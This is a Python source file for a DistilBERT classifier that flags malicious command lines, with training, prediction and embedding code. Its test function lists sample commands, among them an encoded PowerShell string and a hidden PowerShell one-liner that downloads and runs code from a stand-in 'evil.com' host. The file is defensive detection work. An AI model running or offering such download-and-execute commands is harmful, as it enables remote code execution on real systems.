"""
CommandLine Transformer using DistilBERT for malicious command detection
Pre-trained on general text, fine-tuned on PowerShell malware corpus
"""
import torch
import torch.nn as nn
from transformers import (
    AutoTokenizer,
    AutoModel,
    AutoModelForSequenceClassification,
    Trainer,
    TrainingArguments,
    EarlyStoppingCallback
)
from datasets import Dataset
import pandas as pd
import numpy as np
from pathlib import Path
import joblib
from sklearn.metrics import accuracy_score, precision_recall_fscore_support, roc_auc_score
from tqdm import tqdm
import sys
sys.path.append('.')

from src.utils.device_config import get_device

class CommandLineTransformer:
    """
    Transformer model for command-line malware detection
    Uses DistilBERT as base model with fine-tuning on security data
    """

    def __init__(
        self,
        model_name='distilbert-base-uncased',
        max_length=512,
        device=None,
        use_pretrained_weights=True
    ):
        """
        Initialize CommandLineTransformer

        Args:
            model_name: HuggingFace model name
            max_length: Maximum sequence length
            device: Device for inference (auto-detected if None)
            use_pretrained_weights: Load pre-trained weights if True
        """
        self.model_name = model_name
        self.max_length = max_length
        self.device = device if device else get_device()

        print(f"Initializing CommandLineTransformer with {model_name}")
        print(f"Device: {self.device}")

        # Load tokenizer
        self.tokenizer = AutoTokenizer.from_pretrained(model_name)

        # Load model for classification (binary: benign/malicious)
        if use_pretrained_weights:
            self.model = AutoModelForSequenceClassification.from_pretrained(
                model_name,
                num_labels=2,  # Binary classification
                problem_type="single_label_classification"
            )
        else:
            # Initialize with random weights for training from scratch
            from transformers import AutoConfig
            config = AutoConfig.from_pretrained(model_name, num_labels=2)
            self.model = AutoModelForSequenceClassification.from_config(config)

        self.model.to(self.device)
        self.is_trained = False

    def preprocess_command(self, command):
        """
        Preprocess command-line string for transformer input

        Args:
            command: Command-line string

        Returns:
            Preprocessed command
        """
        if pd.isna(command) or command == '':
            return '[EMPTY]'

        # Basic cleaning
        command = str(command).strip()

        # Truncate very long commands
        if len(command) > 10000:
            command = command[:10000] + '...'

        return command

    def tokenize_batch(self, commands):
        """
        Tokenize batch of commands

        Args:
            commands: List of command strings

        Returns:
            Tokenized inputs (dict with input_ids, attention_mask)
        """
        processed = [self.preprocess_command(cmd) for cmd in commands]

        encodings = self.tokenizer(
            processed,
            padding=True,
            truncation=True,
            max_length=self.max_length,
            return_tensors='pt'
        )

        return encodings

    def fine_tune(
        self,
        train_df,
        val_df=None,
        output_dir='models/pretrained/distilbert',
        epochs=3,
        batch_size=16,
        learning_rate=2e-5,
        weight_decay=0.01
    ):
        """
        Fine-tune the model on security data

        Args:
            train_df: Training DataFrame with 'command' and 'is_malicious' columns
            val_df: Validation DataFrame (optional)
            output_dir: Directory to save fine-tuned model
            epochs: Number of training epochs
            batch_size: Training batch size
            learning_rate: Learning rate
            weight_decay: Weight decay for regularization

        Returns:
            Training metrics
        """
        print(f"\n{'='*80}")
        print("FINE-TUNING COMMAND-LINE TRANSFORMER")
        print(f"{'='*80}\n")

        print(f"Training samples: {len(train_df)}")
        if val_df is not None:
            print(f"Validation samples: {len(val_df)}")

        # Prepare datasets
        def prepare_dataset(df):
            return Dataset.from_dict({
                'text': df['command'].tolist(),
                'label': df['is_malicious'].tolist()
            })

        train_dataset = prepare_dataset(train_df)
        val_dataset = prepare_dataset(val_df) if val_df is not None else None

        # Tokenize datasets
        def tokenize_function(examples):
            return self.tokenizer(
                examples['text'],
                padding='max_length',
                truncation=True,
                max_length=self.max_length
            )

        train_dataset = train_dataset.map(tokenize_function, batched=True)
        if val_dataset:
            val_dataset = val_dataset.map(tokenize_function, batched=True)

        # Define compute metrics function
        def compute_metrics(eval_pred):
            logits, labels = eval_pred
            predictions = np.argmax(logits, axis=-1)
            probs = torch.softmax(torch.tensor(logits), dim=-1)[:, 1].numpy()

            precision, recall, f1, _ = precision_recall_fscore_support(
                labels, predictions, average='binary'
            )
            acc = accuracy_score(labels, predictions)

            try:
                auc = roc_auc_score(labels, probs)
            except:
                auc = 0.0

            return {
                'accuracy': acc,
                'precision': precision,
                'recall': recall,
                'f1': f1,
                'auc': auc
            }

        # Training arguments
        output_dir_path = Path(output_dir)
        output_dir_path.mkdir(parents=True, exist_ok=True)

        training_args = TrainingArguments(
            output_dir=str(output_dir_path),
            eval_strategy="epoch" if val_dataset else "no",
            save_strategy="epoch",
            learning_rate=learning_rate,
            per_device_train_batch_size=batch_size,
            per_device_eval_batch_size=batch_size,
            num_train_epochs=epochs,
            weight_decay=weight_decay,
            load_best_model_at_end=True if val_dataset else False,
            metric_for_best_model='f1' if val_dataset else None,
            logging_dir=f'{output_dir}/logs',
            logging_steps=10,
            save_total_limit=2,
            fp16=False,  # Disable for MPS
            dataloader_num_workers=0,  # Safer for MPS
            remove_unused_columns=True,
            report_to='none'  # Disable wandb/tensorboard
        )

        # Initialize Trainer
        trainer = Trainer(
            model=self.model,
            args=training_args,
            train_dataset=train_dataset,
            eval_dataset=val_dataset,
            compute_metrics=compute_metrics,
            callbacks=[EarlyStoppingCallback(early_stopping_patience=2)] if val_dataset else None
        )

        # Train
        print("\nStarting training...")
        train_result = trainer.train()

        # Evaluate
        if val_dataset:
            print("\nEvaluating on validation set...")
            eval_result = trainer.evaluate()

            print(f"\nValidation Results:")
            print(f"  Accuracy:  {eval_result['eval_accuracy']:.4f}")
            print(f"  Precision: {eval_result['eval_precision']:.4f}")
            print(f"  Recall:    {eval_result['eval_recall']:.4f}")
            print(f"  F1 Score:  {eval_result['eval_f1']:.4f}")
            print(f"  AUC:       {eval_result['eval_auc']:.4f}")

        # Save model
        trainer.save_model(str(output_dir_path / 'final_model'))
        self.tokenizer.save_pretrained(str(output_dir_path / 'final_model'))

        print(f"\n✅ Model saved to {output_dir_path / 'final_model'}")

        self.is_trained = True

        return train_result

    def predict_batch(self, commands, return_embeddings=False):
        """
        Predict on batch of commands

        Args:
            commands: List of command strings
            return_embeddings: If True, return embeddings instead of predictions

        Returns:
            predictions: Array of probabilities [0-1] for malicious class
            embeddings: Optional - CLS token embeddings
        """
        self.model.eval()

        if isinstance(commands, str):
            commands = [commands]

        # Tokenize
        encodings = self.tokenize_batch(commands)
        encodings = {k: v.to(self.device) for k, v in encodings.items()}

        with torch.no_grad():
            outputs = self.model(**encodings, output_hidden_states=return_embeddings)

        # Get predictions
        logits = outputs.logits
        probs = torch.softmax(logits, dim=-1)[:, 1].cpu().numpy()  # Probability of malicious class

        if return_embeddings:
            # Get CLS token embeddings from last hidden state
            hidden_states = outputs.hidden_states[-1]  # Last layer
            cls_embeddings = hidden_states[:, 0, :].cpu().numpy()  # CLS token
            return probs, cls_embeddings

        return probs

    def get_embeddings(self, commands):
        """
        Get command-line embeddings for feature engineering

        Args:
            commands: List of command strings

        Returns:
            embeddings: numpy array of shape (n_commands, embedding_dim)
        """
        _, embeddings = self.predict_batch(commands, return_embeddings=True)
        return embeddings

    def save(self, path):
        """Save model and configuration"""
        path = Path(path)
        path.mkdir(parents=True, exist_ok=True)

        # Save model and tokenizer
        self.model.save_pretrained(str(path))
        self.tokenizer.save_pretrained(str(path))

        # Save metadata
        metadata = {
            'model_name': self.model_name,
            'max_length': self.max_length,
            'is_trained': self.is_trained
        }
        joblib.dump(metadata, path / 'metadata.joblib')

        print(f"✅ CommandLineTransformer saved to {path}")

    @classmethod
    def load(cls, path, device=None):
        """Load saved model"""
        path = Path(path)

        # Load metadata
        metadata = joblib.load(path / 'metadata.joblib')

        # Create instance
        instance = cls(
            model_name=metadata['model_name'],
            max_length=metadata['max_length'],
            device=device,
            use_pretrained_weights=False  # We'll load the fine-tuned weights
        )

        # Load fine-tuned model
        instance.model = AutoModelForSequenceClassification.from_pretrained(str(path))
        instance.tokenizer = AutoTokenizer.from_pretrained(str(path))
        instance.model.to(instance.device)
        instance.is_trained = metadata['is_trained']

        print(f"✅ CommandLineTransformer loaded from {path}")

        return instance

def main():
    """Test CommandLineTransformer"""
    print("Testing CommandLineTransformer...")

    # Initialize model
    model = CommandLineTransformer()

    # Test commands
    test_commands = [
        "powershell.exe Get-Process",  # Benign
        "powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA",  # Malicious (encoded)
        "cmd.exe /c dir",  # Benign
        "powershell.exe -w hidden -nop -c IEX (New-Object Net.WebClient).DownloadString('http://evil.com')",  # Malicious
    ]

    # Get predictions (using pre-trained model without fine-tuning)
    print("\nPredictions on test commands:")
    probs = model.predict_batch(test_commands)

    for cmd, prob in zip(test_commands, probs):
        print(f"\nCommand: {cmd[:80]}...")
        print(f"Malicious probability: {prob:.4f}")

    # Get embeddings
    print("\nGenerating embeddings...")
    embeddings = model.get_embeddings(test_commands)
    print(f"Embedding shape: {embeddings.shape}")

    print("\n✅ CommandLineTransformer test complete!")

if __name__ == "__main__":
    main()
